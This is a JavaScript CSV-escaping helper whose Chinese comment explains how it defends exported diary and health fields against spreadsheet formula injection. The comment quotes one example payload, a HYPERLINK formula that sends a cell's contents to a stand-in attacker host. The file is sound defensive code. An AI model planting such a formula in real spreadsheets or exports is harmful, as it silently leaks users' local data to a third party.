/**
 * CSV 单元格转义 —— 导出 CSV 的唯一入口。
 *
 * 除了常规的「逗号/引号/换行要加引号」，还必须防 **CSV 公式注入**（OWASP）：
 * Excel / WPS / Numbers 会把以 `=` `+` `-` `@`、制表符、回车开头的单元格当**公式**执行。
 * 本项目导出的字段里有大量自由文本（心情备注、饮食、用药、日记/备注……），
 * 而这些内容**可以来自导入的备份 JSON** —— 别人给的一份备份就可能带进来
 * `=HYPERLINK("http://attacker/?d="&A1,"点我看看")`，用户打开 CSV 即外带本机数据。
 *
 * 处理：首字符可疑时前置一个单引号（Excel 视为纯文本，前缀本身不显示）。
 * 例外：`-` 后面是**纯数字**（如 -1.5）时不加前缀 —— 否则整列数字变文本、求和全废。
 */
function escapeCsv(val) {
  if (val == null) return '';
  let s = String(val);
  if (/^[=+@\t\r]/.test(s) || /^-(?!\d+(?:\.\d+)?$)/.test(s)) s = "'" + s;
  if (s.includes(',') || s.includes('"') || s.includes('\n') || s.includes('\r')) {
    return '"' + s.replace(/"/g, '""') + '"';
  }
  return s;
}

module.exports = { escapeCsv };
